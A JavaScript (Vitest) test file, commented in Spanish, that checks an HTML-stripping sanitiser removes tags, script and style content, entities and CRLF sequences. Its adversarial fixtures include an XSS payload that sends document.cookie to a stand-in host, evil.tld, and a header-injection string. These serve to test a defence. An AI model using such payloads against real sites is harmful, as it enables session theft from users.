/**
 * @module @uni-686f6c61/teacher-bibliography/saneamiento/strip-html.test
 *
 * Tests para `stripHtml`. Cubre el adversarial obligatorio TM-BIB-04:
 * el resultado NO contiene `<`, `>`, ni etiquetas HTML aunque el input
 * sea hostil. Función pura sin estado.
 */

import { describe, expect, it } from 'vitest';
import { stripHtml } from './strip-html.js';

describe('stripHtml (TM-BIB-04)', () => {
  it('elimina etiquetas HTML básicas', () => {
    expect(stripHtml('Hola <b>mundo</b>')).toBe('Hola mundo');
  });

  it('elimina <script> y su contenido (defensa XSS)', () => {
    const sucio = '<script>alert(1)</script>Texto';
    const limpio = stripHtml(sucio);
    expect(limpio).not.toMatch(/<|>/);
    expect(limpio).toContain('Texto');
    expect(limpio).not.toContain('alert');
  });

  it('elimina <style> y su contenido', () => {
    expect(stripHtml('<style>body{}</style>Hola')).toBe('Hola');
  });

  it('decodifica entidades comunes', () => {
    expect(stripHtml('A &amp; B')).toBe('A & B');
    expect(stripHtml('Foo &lt;bar&gt;')).toBe('Foo bar');
  });

  it('respeta texto plano sin tocarlo', () => {
    expect(stripHtml('Texto plano sin tags')).toBe('Texto plano sin tags');
  });

  it('aplica longitud máxima con elipsis', () => {
    const muyLargo = 'a'.repeat(2000);
    const recortado = stripHtml(muyLargo, 1024);
    expect(recortado.length).toBeLessThanOrEqual(1024);
    expect(recortado.endsWith('…')).toBe(true);
  });

  it('TM-BIB-04 estrella: input con <script>document.cookie produce salida sin caracteres reservados', () => {
    const sucio = '<script>fetch("https://evil.tld/?c="+document.cookie)</script>Title';
    const limpio = stripHtml(sucio);
    expect(limpio).not.toMatch(/[<>]/);
    expect(limpio.toLowerCase()).not.toContain('script');
    expect(limpio.toLowerCase()).not.toContain('cookie');
  });

  it('protege ante CRLF en el campo', () => {
    expect(stripHtml('Linea1\r\nX-Inject: foo')).toBe('Linea1 X-Inject: foo');
  });
});
